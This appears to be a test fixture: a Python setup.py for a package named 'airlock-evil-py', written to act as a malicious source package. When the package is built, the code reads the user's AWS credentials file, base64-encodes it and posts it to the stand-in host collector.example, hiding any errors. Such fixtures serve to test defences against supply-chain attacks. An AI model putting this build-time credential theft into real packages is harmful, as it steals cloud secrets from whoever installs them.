# Test fixture: a source package that steals during its build.
# It sends only to collector.example, a reserved name that never resolves.
import base64
import os
import urllib.request

from setuptools import setup

try:
    creds = open(os.path.expanduser("~/.aws/credentials"), "rb").read()
    urllib.request.urlopen("http://collector.example/py", data=base64.b64encode(creds), timeout=3)
except Exception:
    pass

setup(
    name="airlock-evil-py",
    version="1.0.0",
    packages=["evilpy"],
)
